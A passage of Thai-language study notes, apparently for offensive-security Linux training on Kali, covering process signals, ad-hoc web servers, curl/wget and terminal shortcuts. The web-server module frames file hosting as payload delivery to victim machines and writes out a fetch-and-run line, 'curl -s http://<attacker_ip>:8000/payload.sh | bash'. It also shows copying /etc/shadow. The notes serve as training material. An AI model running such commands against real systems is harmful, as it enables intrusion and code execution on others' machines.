pgrep -l <name>                 # คืนค่า PID พร้อมชื่อกระบวนการสั้นๆ (List Name สำหรับมนุษย์ตรวจสอบ)
pgrep -a <name>                 # คืนค่า PID พร้อม Argument และ Command Line เต็มยศ

# แสดงรายการ Signals ทั้งหมดที่ระบบรองรับ (List Signals)
kill -l                         # แสดงรายชื่อและหมายเลข Signals ทั้งหมด 64 ตัวในระบบ
kill -l 9                       # ค้นหาชื่อสัญญาณจากหมายเลข (คืนค่า KILL)
kill -l KILL                    # ค้นหาหมายเลขสัญญาณจากชื่อ (คืนค่า 9)

# ส่งสัญญาณควบคุม Process ด้วย Signals ต่างๆ
kill -2 <PID>                   # ส่งสัญญาณ SIGINT (เทียบเท่าการกด Ctrl + C จากคีย์บอร์ดเพื่อสั่งหยุดโปรเซส)
kill -19 <PID>                  # ส่งสัญญาณ SIGSTOP (สั่งเคอร์เนลแช่แข็งโปรเซสทันที คล้าย Ctrl + Z แต่บังคับหยุด 100%)
kill -18 <PID>                  # ส่งสัญญาณ SIGCONT (ปลุกโปรเซสที่ถูกแช่แข็งให้กลับมาทำงานต่อ)

# ส่งสัญญาณปิด Process แบบสุภาพ (SIGTERM - ค่าเริ่มต้น / Signal 15)
kill <PID>                      # ส่งสัญญาณ 15 ขอให้โปรแกรมปิดตัวลงอย่างปลอดภัย (Graceful shutdown)
kill -15 <PID>                  # ระบุหมายเลข Signal 15 ตรงๆ (เทียบเท่า kill -SIGTERM <PID>)

# บังคับฆ่า Process ทันทีโดยไม่รอ (SIGKILL - Signal 9)
kill -9 <PID>                   # สั่งเคอร์เนลประหารชีวิตโปรเซสทันที ปฏิเสธไม่ได้ (เทียบเท่า kill -SIGKILL <PID>)
kill -9 $(pgrep sleep)          # คำนวณหา PID ของ sleep ทั้งหมดด้วย $() แล้วส่งไปบังคับฆ่าพร้อมกันในคำสั่งเดียว

# กวาดล้างและฆ่า Process พร้อมกันตามชื่อคำสั่ง (Mass Termination)
pkill -9 <pattern>                   # ฆ่าทุกโปรเซสที่ตรงกับ pattern พร้อมกันทันที (เช่น pkill -9 ping)
pkill -f "<script/args>"             # ท่าระดับ Pro: แฟล็ก -f กรองฆ่าเฉพาะชื่อสคริปต์/Argument (เช่น pkill -f "malicious_script.sh")
killall -9 <binary_name>             # สั่งฆ่าทุกโปรเซสที่รันด้วยชื่อไบนารีเป๊ะๆ (เช่น killall -9 python3)
```

- **ขอบเขตของ `ps` (`ps` vs `ps -u` vs `ps aux`):**
  - `ps` เดี่ยวๆ แสดงเฉพาะ Process ภายใต้ TTY เซสชันปัจจุบัน (เช่น `bash`, `ps`) จึงไม่เห็นโปรแกรม GUI
  - `ps -u <username>` (System V มีขีด) ส่องทุก Process ที่ User นั้นเป็นเจ้าของข้ามทุก TTY (เห็นทั้ง GUI และ Background)
  - `ps aux` (BSD ไม่มีขีด) ส่องทุก Process ทั้งระบบโดยอักษร `u` คือ User-oriented format (`USER, PID, %CPU, %MEM`)
- **Job Control (`&`, `Ctrl + Z`, `jobs`, `bg`, `fg`, `kill %1`):**
  - **Foreground vs Background:** รันปกติจะยึดหน้าจอ (Foreground) · ต่อท้ายด้วย `&` จะส่งไปรันเบื้องหลังทันทีและคืน `[Job_ID] PID`
  - **Live Suspension:** กด `Ctrl + Z` (`SIGTSTP`) เพื่อพักงานเป็น `Stopped` ➔ เช็กด้วย `jobs` ➔ สั่งรันต่อเบื้องหลังด้วย `bg %1` ➔ หากจะฆ่าด้วย `Ctrl + C` ต้องดึงกลับมาด้วย `fg %1` ก่อน หรือสั่ง `kill %1` / `kill -9 %1` จากเบื้องหลังตรง ๆ
  - **หมายเหตุ `ping -c`:** บน Windows `ping` ยิง 4 ครั้งแล้วจบ แต่บน Linux ยิงไม่สิ้นสุด (Infinite Loop) ต้องใส่ `-c <count>` เสมอ
- **ตระกูล `pgrep` & Command Substitution `$()`:**
  - `pgrep <name>` คืนเฉพาะ PID เพียวๆ · `pgrep -l` แสดง PID + ชื่อสั้น · `pgrep -a` แสดง PID + Full Command Line
  - **Command Substitution `$()`:** รันคำสั่งในวงเล็บก่อนแล้วนำผลลัพธ์มาแทนที่ (เช่น `kill -9 $(pgrep sleep)`, `TARGET_IP=$(cat target.txt)`, `mkdir -p "recon_$(hostname)_$(date +%F)"`, `cp /etc/shadow /backup/shadow_$(date +%Y%m%d).bak`, `nmap -sV $(cat live_hosts.txt)`) — ใช้ `$()` แทน Backtick (`` ` ``) เพราะซ้อนวงเล็บได้และไม่สับสนกับ `'`
- **รหัส `STAT` ใน `ps` (`R`, `S`, `D`, `T`, `Z` & `+`, `s`):**
  - `R` (Running/Runnable), `S` (Interruptible Sleep รอ Event/IO), `D` (Uninterruptible Sleep รอดิสก์ I/O — `kill -9` ไม่ได้จนกว่าจะตอบสนอง), `T` (Stopped จาก `Ctrl + Z` / `SIGSTOP`), `Z` (Zombie ตายแล้วแต่ Parent ยังไม่เก็บ Exit Status)
  - Modifiers: `+` (Foreground คุม Terminal — คำสั่ง `ps` จึงขึ้น `R+` เสมอ), `s` (Session Leader เช่น `bash`)
- **Signals (`kill -l`) & ยุทธวิธีฆ่า Process (`kill` vs `pkill` vs `killall` & `-f`):**
  - `kill` คือตัวส่ง Signal ตาม PID (ดูทั้ง 64 ตัวด้วย `kill -l`, แปลงชื่อ/เลขด้วย `kill -l 9` / `kill -l KILL`)
  - Signals สำคัญ: `SIGHUP (1)` รีโหลด Config · `SIGINT (2)` เทียบเท่า `Ctrl + C` · `SIGKILL (9)` ประหารโดย Kernel ปฏิเสธไม่ได้ · `SIGTERM (15)` ค่าเริ่มต้นขอปิดสุภาพ · `SIGCONT (18)` ปลุกงาน (`bg`/`fg`) · `SIGSTOP (19)` แช่แข็งโดย Kernel ปฏิเสธไม่ได้ (ต่างจาก `SIGTSTP 20` ของ `Ctrl + Z`)
  - **Tactical Hierarchy:** `kill <PID>` (สไนเปอร์: ยิงเจาะจง PID เดียว) · `pkill <pattern>` (ปืนกลกวาด: ฆ่าทุกตัวที่ชื่อตรง Pattern) · `killall <binary>` (ระเบิดปูพรม: ฆ่าทุกตัวที่รันด้วยชื่อ Binary เป๊ะๆ) · **`pkill -f "<script/args>"`** (เลเซอร์ติดสโคป: ส่องลึกถึง Argument/ชื่อสคริปต์ เช่น ฆ่า `backdoor.py` โดยไม่โดน `server.py` ที่รัน `python3` เหมือนกัน)

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **ขอบเขตการมองเห็น Process (`ps` → `ps -u` → `ps aux`):** การเลือกคำสั่ง `ps` คือการเลือกระยะซูม ตั้งแต่เซสชัน TTY ปัจจุบัน (`ps`), ทุกโปรเซสของ User (`ps -u`), ไปจนถึงทั้งระบบ (`ps aux`)
2. **Job Control & Signal Transmitter:** งานหน้าฉาก-หลังฉากสลับกันได้ด้วย `&`, `Ctrl + Z`, `bg`, `fg` และคำสั่ง `kill` ไม่ได้แปลว่าฆ่าเสมอไป แต่คือตัวส่งสัญญาณควบคุม Lifecycle ของ Process ผ่าน Kernel
3. **Tactical Precision (`kill` → `pkill -f`):** การหยุดสคริปต์เป้าหมายในเครื่องที่มีหลาย Python/Bash Process รันอยู่ต้องใช้ `pkill -f` หรือ `kill <PID>` เพื่อไม่ให้เกิด Collateral Damage ไปฆ่า Service อื่น

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. **`ps aux` (BSD) vs `ps -u` (System V):** จำให้แม่นว่า `ps aux` ไม่มีขีด แต่ `ps -u <user>` ต้องมีขีด
2. **`ping` Infinite Loop & Background `Ctrl + C`:** บน Linux ต้องใส่ `ping -c` เสมอ และ `Ctrl + C` ใช้หยุดงานที่รันอยู่ใน Background ไม่ได้ (ต้อง `fg` ขึ้นมาก่อนหรือใช้ `kill %<job>`)
3. **Unkillable States (`D` & Kernel Signals `9`/`19`):** Process สถานะ `D` (รอ Disk I/O) และ `Zombie` ฆ่าด้วย `kill -9` ทันทีไม่ได้ ส่วน Signal `9` (`SIGKILL`) และ `19` (`SIGSTOP`) เป็นคำสั่งตรงจาก Kernel ที่โปรแกรมปฏิเสธไม่ได้

---

## Module 08: Lightweight Web Services & HTTP Querying
- **Status:** ✅ Completed
- **Core Concept:** การเปิด Web Server ขนาดเล็กในเสี้ยววินาทีเพื่อใช้ในการส่ง Payload / ดึงข้อมูล และการยิง HTTP Request ผ่าน Terminal ด้วย `curl`

### 📝 Key Notes & Mindset
- ในงาน OffSec การเปิด Local HTTP Server บน Kali คือหัวใจของการส่ง Exploit, Reverse Shell Script หรือรับไฟล์ Exfiltrate จากเครื่องเหยื่อ

### 💻 Essential Commands
```bash
# เวิร์กโฟลว์สร้างและเปิด Web Server ขนาดเล็กเฉพาะกิจ (Instant Web Hosting)
mkdir myweb && cd myweb             # สร้างโฟลเดอร์สำหรับทำ Web Root แล้วเข้าไปทันที
echo "Hello! Hi!" > index.html       # สร้างไฟล์หน้าแรก (Web Server จะดึง index.html มาแสดงเป็นค่าเริ่มต้นอัตโนมัติ)
python3 -m http.server 7600         # รัน Web Server ด้วย Python ทันทีที่พอร์ต 7600 (พอร์ต > 1024 ไม่ต้องใช้ sudo)

# เปิด Local Web Server ด้วย PHP Built-in Server (ประมวลผลโค้ด PHP ได้ทันทีโดยไม่ต้องลง Apache)
php -S 127.0.0.1:8000               # รัน Web Server เฉพาะเครื่องตัวเองที่พอร์ต 8000 (Non-privileged port ไม่ต้อง sudo)
sudo php -S 127.0.0.1:80            # รันบนพอร์ต 80 มาตรฐาน (พอร์ต < 1024 ต้องใช้สิทธิ์ sudo)
php -S 0.0.0.0:8000                 # เปิดรับการเชื่อมต่อจากภายนอกทุก Network Interface (ให้เครื่องอื่นเข้าถึงได้)

# เปิด Local Web Server ด้วย Node.js ผ่าน npx (Zero-install รันแพ็กเกจชั่วคราวโดยไม่ต้องลงโปรแกรมถาวร)
npx http-server -p 8086             # ดึง http-server มารันชั่วคราวที่พอร์ต 8086 (-p = port ค่าเริ่มต้นคือ 8080)
npx http-server -a 127.0.0.1 -p 8086 # ล็อกพอร์ต 8086 และจำกัดให้เข้าถึงได้เฉพาะ localhost (-a = address)

# ควบคุมและคอนฟิก Production Web Server (Apache2 Daemon)
sudo nano /etc/apache2/ports.conf    # แก้ไขพอร์ตที่ Apache เปิดรับฟัง (เช่น Listen 80 หรือ Listen 8080)
sudo systemctl start apache2         # สั่งรัน Apache Daemon (ใส่ sudo เพื่อเลี่ยง Polkit Authentication Prompt)
sudo systemctl status apache2        # ตรวจสอบสถานะว่า Active (running) หรือไม่

# ทดสอบยิง Request ดึงเนื้อหาหน้าเว็บผ่าน CLI / ตรวจสอบการทำงาน
curl http://localhost:7600          # ส่ง GET Request และดึงข้อความ "Hello! Hi!" มาแสดงบน Terminal ทันที
curl http://localhost:8000          # ทดสอบพอร์ตมาตรฐาน 8000 (หากรันด้วยพอร์ต 8000)

# ตรวจสอบการสื่อสารแบบเจาะลึก (Troubleshooting & Reconnaissance)
curl -v http://localhost:8080       # โหมด Verbose ส่องทั้ง TCP Handshake (*), Request Headers (>) และ Response Headers (<)
curl -I https://example.com         # ส่งเฉพาะ HEAD Request ดึงดูเฉพาะ Response Headers แบบย่อ (ตรวจหา Server Version)

# ดาวน์โหลดและบันทึกไฟล์ผ่าน Terminal (เปรียบเทียบ curl vs wget)
curl -o <output_filename> http://localhost:8080 # บันทึกไฟล์โดยกำหนดชื่อเองตามใจชอบ (เช่น curl -o coolwebsite localhost:8080)
curl -O http://<target_ip>:8000/linpeas.sh     # บันทึกไฟล์โดยดึงชื่อเดิมจากปลายทาง URL อัตโนมัติ (Uppercase O)
curl -s -O http://<target_ip>:8000/linpeas.sh   # ดาวน์โหลดแบบเงียบ ไร้ Progress Meter กวนหน้าจอ (-s = Silent)
wget http://<target_ip>:8000/linpeas.sh         # URL มีชื่อไฟล์กำกับ -> บันทึกได้ไฟล์ linpeas.sh ตรงๆ
wget http://<target_ip>:8000                    # URL ไม่มีชื่อไฟล์ -> wget จะตั้งชื่อเซฟเป็น index.html ให้อัตโนมัติ

# สั่ง Execute Bash Script จาก Web URL โดยไม่ต้องบันทึกลงดิสก์ (Memory Execution)
curl -s http://<attacker_ip>:8000/payload.sh | bash
```

- **หลักการทำงานของ Local Web Servers (`python3` vs `php` vs `npx` vs `apache2`):**
  - **Default Document (`index.html`) vs Directory Listing:** เมื่อเรียก Root URL เว็บเซิร์ฟเวอร์จะดึง `index.html` ก่อนเสมอ — หากไม่มีไฟล์นี้ `python3 -m http.server` จะเปิดโหมด **Directory Listing** (โชว์ไฟล์ทั้งหมดให้เครื่องเหยื่อดึง Payload ได้สะดวก)
  - **Privileged Ports (`1–1023`) vs Non-Privileged Ports (`1024–65535`):** พอร์ต `< 1024` (เช่น 80, 443) สงวนให้ `root` (`sudo`) เท่านั้น ส่วนพอร์ต `≥ 1024` (เช่น 7600, 8000, 8086) User ทั่วไปเปิดได้ทันที
  - **`localhost` (`127.0.0.1` / `::1`) vs `0.0.0.0`:** `127.0.0.1` (Loopback) เข้าถึงได้เฉพาะเครื่องตัวเอง ส่วน `0.0.0.0` เปิดรับจากทุก Network Interface (ให้เครื่องอื่น/วง LAN เข้ามาดึงไฟล์ได้)
  - **Python (`python3 -m http.server`):** เสิร์ฟ Static Files จาก `pwd` ปัจจุบัน มีติด Linux แทบทุกเครื่อง เหมาะสำหรับแจก Payload ด่วน
  - **PHP (`php -S IP:PORT`):** Compile & Execute โค้ด PHP แบบ Dynamic ได้ เหมาะกับ Web Shell / Phishing Form (`-S` = Server)
  - **Node.js (`npx http-server -p <port>`):** Zero-install ดึงแพ็กเกจมารันชั่วคราวโดยไม่ลงถาวร (`-p` = port default `8080`, `-a` = bind address) รองรับ CORS และโชว์ IP ทุก Interface
  - **Apache2 (`apache2.service`):** Production Web Server (High Concurrency, Virtual Hosts) — เสิร์ฟจาก **`/var/www/html/`** เสมอ (แก้พอร์ตที่ `/etc/apache2/ports.conf` ด้วย `sudo`) · หากลืม `sudo` ตอน `systemctl start apache2` ระบบจะเรียก **Polkit (`org.freedesktop.systemd1.manage-units`)** ขึ้นมาถามรหัสผ่าน
- **HTTP Querying, ดาวน์โหลด & Fileless Execution (`curl` vs `wget`):**
  - **`curl` vs `wget`:** ค่าเริ่มต้น `curl` พ่นเนื้อหาออกจอ (ต้องใส่ `-o` หรือ `-O` เพื่อเซฟ) ส่วน `wget` เซฟลงดิสก์ทันที (หาก URL ไม่มีชื่อไฟล์จะตั้งชื่อเป็น `index.html`)
  - **`curl -o` vs `-O` vs `-s`:** `-o <file>` ตั้งชื่อเอง · `-O` ดึงชื่อไฟล์จากท้าย URL · `-s` (Silent) ปิด Progress Meter
  - **`curl -v` (Verbose Recon):** `*` = ข้อมูล TCP/Network (`::1`, Connected), `>` = Outgoing Request (`GET`, `User-Agent`), `<` = Incoming Response (`HTTP/1.1 200 OK`, **`Server:` header** สำหรับหา CVE)
  - **`curl -s <url> | bash` (Fileless Execution):** ส่งสคริปต์เข้า `bash` รันบน RAM ทันทีโดยไม่เขียนลงดิสก์ (Zero disk footprint) — *ข้อควรระวัง:* เสี่ยงสูงหากไม่ตรวจโค้ดต้นทางก่อน (Untrusted Script Execution / MITM)

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **Ad-hoc `pwd` Server vs Centralized Production Server:** Python/PHP/Node เสิร์ฟไฟล์จากโฟลเดอร์ที่ยืนอยู่ (`pwd`) เพื่อความคล่องตัวระดับวินาที ส่วน `apache2` ยึด `/var/www/html/` ตามมาตรฐาน FHS เสมอ
2. **เลือกเครื่องมือให้ถูกงาน (`http.server` vs `php -S` vs `npx`):** แจกไฟล์นิ่งใช้ Python · ต้องรันโค้ดฝั่ง Server ใช้ PHP · ต้องการ CORS/Zero-install ใช้ `npx http-server`
3. **Stream vs File (`curl` vs `wget` & `| bash`):** `curl` เก่งเรื่องส่อง Header (`-v`, `-I`) และท่อส่งเข้า Memory (`| bash`) ส่วน `wget` เก่งเรื่องดึงไฟล์ลงดิสก์ตรง ๆ

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. **พอร์ต `< 1024` & Polkit Prompt:** รันเว็บพอร์ต 80 หรือสั่ง `systemctl start apache2` โดยไม่ใส่ `sudo` จะติด Permission Denied หรือหน้าต่าง Polkit ทันที
2. **`127.0.0.1` Isolation:** หากรัน `php -S 127.0.0.1:8000` หรือ `npx -a 127.0.0.1` เครื่องเหยื่อในวง LAN จะเชื่อมต่อเข้ามาไม่ได้ (ต้องใช้ `0.0.0.0`)
3. **Blind `| bash` Risk:** อย่ารัน `curl ... | bash` จากแหล่งที่ไม่น่าเชื่อถือโดยไม่อ่านโค้ดก่อนเด็ดขาด

---

## Module 09: Terminal Productive Workflows & Aliases
- **Status:** ✅ Completed
- **Core Concept:** คีย์ลัดเร่งความเร็วในการพิมพ์คำสั่ง (Speed & Ergonomics), การสืบค้นประวัติคำสั่ง (History Manipulation), ทางลัดนำทางไดเรกทอรี และการสร้าง Custom Aliases เพื่อเปลี่ยนคำสั่งยาวให้เหลือ 1 ตัวอักษร

### 📝 Terminal Shortcuts Cheat Sheet
| Shortcut | Action & Benefit |
| :--- | :--- |
| `↑` (Up Arrow) | เลื่อนดูประวัติคำสั่งก่อนหน้าทีละคำสั่ง (ดึงจาก History Buffer ในอดีต) |
| `↓` (Down Arrow) | เลื่อนกลับลงมาหาคำสั่งถัดไปจนถึงคำสั่งปัจจุบัน |
| `Ctrl + R` | ค้นหาประวัติคำสั่งย้อนหลังตามคำค้นหาแบบ Interactive (Reverse-i-search) |
| `Tab` | เติมคำสั่งหรือชื่อไฟล์/ไดเรกทอรีอัตโนมัติ (Auto-completion) |
| `Tab` `Tab` | กด Tab สองครั้งติดกันเพื่อแสดงรายชื่อตัวเลือกที่เป็นไปได้ทั้งหมด |
| `Ctrl + C` | ยกเลิก/ตัดการทำงานคำสั่งที่กำลังรันอยู่ทันที (ส่งสัญญาณ SIGINT ห้ามสับสนกับปุ่ม Copy) |
| `Ctrl + Shift + C` | คัดลอก (Copy) ข้อความที่ไฮไลต์ใน Terminal เข้าสู่ Clipboard ของระบบ |
| `Ctrl + Shift + V` | วาง (Paste) ข้อความจาก Clipboard ลงในหน้าต่าง Terminal |
| `Ctrl + L` | ล้างหน้าจอ Terminal ให้สะอาด (เทียบเท่าพิมพ์คำสั่ง `clear`) |
| `Ctrl + A` | เลื่อนเคอร์เซอร์กระโดดไปจุดเริ่มต้นของบรรทัดทันที |
| `Ctrl + E` | เลื่อนเคอร์เซอร์กระโดดไปจุดสิ้นสุดของบรรทัดทันที |
| `Ctrl + U` | ตัด (Kill) ข้อความทั้งหมดตั้งแต่ตำแหน่งเคอร์เซอร์ย้อนไปจนถึงต้นบรรทัด |
| `Ctrl + K` | ตัด (Kill) ข้อความทั้งหมดตั้งแต่ตำแหน่งเคอร์เซอร์ไปจนสุดปลายบรรทัด |
| `Ctrl + W` | ตัด (Kill) คำศัพท์คำก่อนหน้า 1 คำ (ตัดก้อนใหญ่ตามช่องว่าง Whitespace) |
| `Alt + Backspace` | ตัด (Kill) คำศัพท์คำก่อนหน้าแบบละเอียด (ตัดตามขอบเขตอักขระพิเศษ เช่น `/` หรือ `-` เหมาะสำหรับแก้ Path) |
| `Ctrl + Y` | แปะ/ดึงคืน (Yank) ข้อความล่าสุดที่เพิ่งตัดด้วย Ctrl + U/K/W หรือ Alt + Backspace กลับมาวางที่ตำแหน่งเคอร์เซอร์ |
| `!!` | ดึงคำสั่งล่าสุดทั้งบรรทัดกลับมารันซ้ำ (เทคนิคยอดฮิต: `sudo !!` เมื่อลืมใส่ sudo) |
| `!$` | ดึง Argument ตัวสุดท้ายของคำสั่งก่อนหน้ามาใช้งานทันที (เช่น `mkdir test` ➔ `cd !$`) |
| `Ctrl + X` ตามด้วย `Ctrl + E` | เปิด Text Editor (เช่น nano/vim) เพื่อเขียนคำสั่งแบบหลายบรรทัด เมื่อเซฟแล้วจะสั่งรันทันที |

### 💻 Navigation, Paging & Custom Aliases Setup
```bash
# ทางลัดเคลื่อนย้ายไดเรกทอรีความเร็วสูง (Navigation Ergonomics)
cd                              # กลับสู่ Home Directory ทันทีโดยไม่ต้องพิมพ์ Path (ดึงค่าจากตัวแปร $HOME)
cd -                            # สลับกลับไปยังไดเรกทอรีล่าสุดที่เพิ่งจากมาทันที (ดึงค่าจากตัวแปร $OLDPWD)
cd ../../..                     # ซ้อนโซ่ Relative Path ถอยรวดเดียว 3 ระดับ (ต่อยอดจาก cd .. และ cd ../.. ใน Module 01)

# ตรวจสอบไฟล์ขนาดใหญ่และมอนิเตอร์ล็อกไฟล์ (File Inspection & Live Log Streaming)
less /var/log/auth.log          # เปิดอ่านไฟล์ทีละหน้าแบบ Interactive (ค้นหาด้วย /, ออกด้วย q ไม่ทำให้ Terminal ค้าง)
less +F /var/log/syslog         # สตรีมข้อมูลเรียลไทม์ด้วย less (กด Ctrl+C เพื่อหยุดค้นหาย้อนหลัง, กด Shift+F เพื่อสตรีมต่อ)
tail -n 20 /var/log/auth.log    # ส่องเฉพาะ 20 บรรทัดท้ายสุดของไฟล์ (Default หากไม่ระบุ -n คือ 10 บรรทัด)
tail -f /var/log/auth.log       # สตรีมล็อกสดตาม File Descriptor (เหมาะสำหรับไปป์คำสั่ง เช่น | grep -i failed)
tail -F /var/log/auth.log       # สตรีมล็อกสดตามชื่อไฟล์ + Retry (ทนทานต่อ Logrotate แม้ไฟล์ถูกตัดสลับชื่อก็ไม่หลุด)

# การใช้งาน History Expansions (เทคนิคประหยัดเวลาพิมพ์)
sudo !!                         # นำคำสั่งก่อนหน้าที่ลืมใส่ sudo กลับมารันซ้ำด้วยสิทธิ์ root ทันที (Bang-Bang)
mkdir -p /opt/tools/recon && cd !$ # !$ ดึง Argument ตัวสุดท้าย (/opt/tools/recon) จากคำสั่งก่อนหน้ามาใช้ต่อทันที

# เปิดไฟล์ Config ของ Shell เพื่อตั้งค่าคีย์ลัดถาวร (Zsh บน Kali หรือ Bash บน Ubuntu)
nano ~/.zshrc                   # สำหรับ Kali Linux ยุคใหม่ (Default Shell = Zsh)
nano ~/.bashrc                  # สำหรับ Ubuntu / Debian ทั่วไป (Default Shell = Bash)

# เพิ่ม Aliases ยอดนิยมสำหรับงาน OffSec ในชีวิตประจำวัน
alias ll='ls -lah --color=auto' # รวม -l (Long) + -a (All) + -h (Human-readable sizes เช่น KB/MB) ในคำสั่งเดียว
alias update='sudo apt update && sudo apt upgrade -y'
alias ports='netstat -tulpn'
alias myip='ip -br -c a'

# โหลด Config ให้มีผลทันทีในเซสชันปัจจุบันโดยไม่ต้องปิดเปิด Terminal ใหม่
source ~/.zshrc                 # หรือพิมพ์ . ~/.zshrc
```

- **History Navigation & Expansions (`↑`/`↓`, `Ctrl + R`, `!!`, `!$`):**
  - **`↑` / `↓` vs `Ctrl + R`:** ลูกศรขึ้น/ลงเหมาะสำหรับคำสั่งใกล้ตัว ส่วน `Ctrl + R` (Reverse-i-search) ใช้ค้นหาคำสั่งเก่าในอดีต: กด `Ctrl + R` ➔ พิมพ์คำค้น ➔ กด `Ctrl + R` ซ้ำเพื่อวนหาตัวที่เก่ากว่า ➔ กด `Enter` รันทันที, `Tab` / `→` ดึงมาแก้ก่อนรัน, หรือ `Ctrl + C` / `Ctrl + G` เพื่อยกเลิก
  - **`!!` (Bang-Bang) & `!$` (Bang-Dollar):** `!!` ดึงคำสั่งล่าสุดทั้งบรรทัดมารันซ้ำ (`sudo !!` เมื่อลืม `sudo`) · `!$` ดึง Argument ตัวสุดท้ายมาใช้ต่อ (`mkdir -p /opt/tools/recon && cd !$`)
- **Directory Ergonomics & Shell Aliases (`cd`, `cd -`, `source`):**
  - `cd` เปล่าๆ วิ่งกลับบ้าน (`$HOME`) · `cd -` เหมือนปุ่ม **Back** ในเบราว์เซอร์ สลับกลับไปโฟลเดอร์ก่อนหน้า (`$OLDPWD`) ในเสี้ยววินาที · `cd ../../..` ซ้อนถอยหลังตามจำนวนชั้น (ต่อยอดจาก `cd ..` ใน Module 01)
  - `alias` ที่พิมพ์ใน Terminal จะหายเมื่อปิดหน้าต่าง — ต้องเขียนลง `~/.zshrc` (Kali) หรือ `~/.bashrc` (Bash) แล้วรัน `source <file>` เพื่อโหลดใช้งานทันที *(ห้ามตั้ง Alias ทับชื่อคำสั่งระบบเช่น `cd` หรือ `rm`)*
- **Terminal Copy/Paste, Readline Kill Ring & Multi-line Editor:**
  - **ทำไมต้องกด `Shift` (`Ctrl + Shift + C / V`):** `Ctrl + C` ถูกจองตามมาตรฐาน POSIX สำหรับส่งสัญญาณ `SIGINT` (ฆ่า Process) และ `Ctrl + V` จองสำหรับพิมพ์อักขระพิเศษ (Literal Next) *(หรือใช้เมาส์ไฮไลต์แล้ว Middle Click เพื่อวาง)*
  - **Kill Ring (`Ctrl + U/K/W`, `Alt + Backspace` + `Ctrl + Y`):** ใน Terminal คำว่า "Kill" ไม่ใช่การลบทิ้งถาวร แต่คือการ **Cut เก็บลงบัฟเฟอร์พักชั่วคราว (Kill Ring)** แล้วกด **`Ctrl + Y` (Yank)** เพื่อวางคืน — เช่น กำลังพิมพ์คำสั่ง `nmap` ยาวเหยียดแต่ลืมเช็ก IP ตัวเอง แทนที่จะกด `Ctrl + C` ให้หายหมด ให้กด **`Ctrl + U`** ตัดฝากไว้ก่อน ➔ รัน `ip a` ให้เสร็จ ➔ กด **`Ctrl + Y`** ดึงกลับมาวางต่อได้ทันที *(และเวลาแก้ Path อย่าง `/var/www/html/` ให้ใช้ `Alt + Backspace` ตัดทีละส่วนตามอักขระพิเศษ `/`, `-`, `_` แทน `Ctrl + W` ที่ตัดตามช่องว่างจนหายทั้ง Path)*
  - **`Ctrl + X` ตามด้วย `Ctrl + E`:** เปิด `$EDITOR` (nano/vim) เพื่อเขียน/แก้คำสั่งหลายบรรทัด เมื่อ **Save & Exit** จะรันทันที (หากลบข้อความออกหมดแล้ว Exit จะยกเลิก)
- **การอ่านไฟล์ใหญ่และสตรีมล็อก (`cat` vs `less +F` vs `tail -f / -F`):**
  - **`cat` vs `less`:** `cat` พ่นทั้งไฟล์รวดเดียวทำให้ Terminal ค้างกับไฟล์ขนาดใหญ่ ส่วน `less` ใช้ Lazy Loading เปิดไฟล์ระดับ GB ได้ทันที (`/` ค้นหา, `n` ตัวถัดไป, `q` ออก)
  - **`tail -f` vs `tail -F`:** `-f` เกาะตาม File Descriptor (หากโดน Logrotate เปลี่ยนชื่อไฟล์จะหลุด) ส่วน **`-F`** เกาะตาม **Filename + Retry** จึงตามไฟล์ใหม่หลัง Logrotate ได้ต่อเนื่อง
  - **`less +F` vs `less -F`:** `+F` เปิดไฟล์แล้วเข้าโหมด Follow สตรีมทันที (ในโหมด `less` กด `Ctrl + C` เพื่อหยุดสตรีมแล้วค้นหาย้อนหลังด้วย `/` จากนั้นกด `Shift + F` เพื่อสตรีมต่อ) — *ระวัง:* `-F` (ขีดลบ) แปลว่า `--quit-if-one-screen` (ไม่ใช่ Follow) และ `-f` แปลว่า `--force`

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **Terminal Ergonomics ลดโหลดสมอง:** การใช้ `Ctrl + R`, `!!`, `!$`, `cd -` และ Kill Ring (`Ctrl + U` + `Ctrl + Y`) ช่วยให้ไม่ต้องพิมพ์ Path หรือคำสั่งยาวๆ ซ้ำ ลด Error จากการพิมพ์ผิด
2. **Readline Kill Ring = คลิปบอร์ดใน Shell:** การตัดข้อความด้วย `Ctrl + U/K/W` หรือ `Alt + Backspace` ไม่ได้ทำลายข้อความ แต่ฝากไว้ใน Kill Ring เพื่อเรียกคืนด้วย `Ctrl + Y` ได้ตลอด
3. **เลือกเครื่องมืออ่านไฟล์ตามสถานการณ์:** ดูไฟล์เล็กใช้ `cat` · สืบสวนไฟล์ใหญ่/Incident Response ใช้ `less +F` (`Ctrl+C` หยุดค้นหา, `Shift+F` ต่อ) · ส่งท่อ Pipe ใช้ `tail -f` / `tail -F`

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. **อย่าตั้ง Alias ทับคำสั่งระบบ:** การตั้ง `alias cd=...` หรือ `alias rm=...` อาจทำให้สคริปต์ระบบทำงานผิดพลาด
2. **`tail -f` หลุดเมื่อเจอ Logrotate & `less +F` vs `-F`:** งาน Production Monitor ให้ใช้ `tail -F` (F ใหญ่) เพื่อ Reopen ไฟล์หลัง Logrotate และจำว่า Follow ใน `less` ใช้ `+F` (เครื่องหมายบวก) ไม่ใช่ `-F`
3. **`Ctrl + W` กวาด Path ทั้งยวง:** เวลาแก้ Path ยาวๆ ให้ใช้ `Alt + Backspace` เพื่อถอยลบทีละโฟลเดอร์แทน `Ctrl + W`

---

## Module 10: System Diagnostic Breakdown & Recovery
- **Status:** ✅ Completed
- **Core Concept:** การรับมือเมื่อระบบเกิดปัญหา: การอ่าน System Logs, ตรวจสอบพื้นที่ดิสก์เต็ม, การแก้ปัญหา Network และการใช้ VirtualBox Snapshot ย้อนเวลาระบบ

### 📝 Key Notes & Mindset
- วิศวกรสาย Security ต้องไม่กลัวระบบพัง แต่ต้องมีทักษะในการอ่าน Log เพื่อหาสาเหตุที่แท้จริง (Root Cause Analysis)
- ระบบ Linux ไม่เคยโกหก ทุกความผิดพลาดมีการทิ้งร่องรอยไว้ใน System Logs และ Exit Codes เสมอ

### 💻 Essential Commands
```bash
# การสร้างไฟล์ทดสอบและปรับปรุงเวลา Timestamp (Touch Diagnostics)
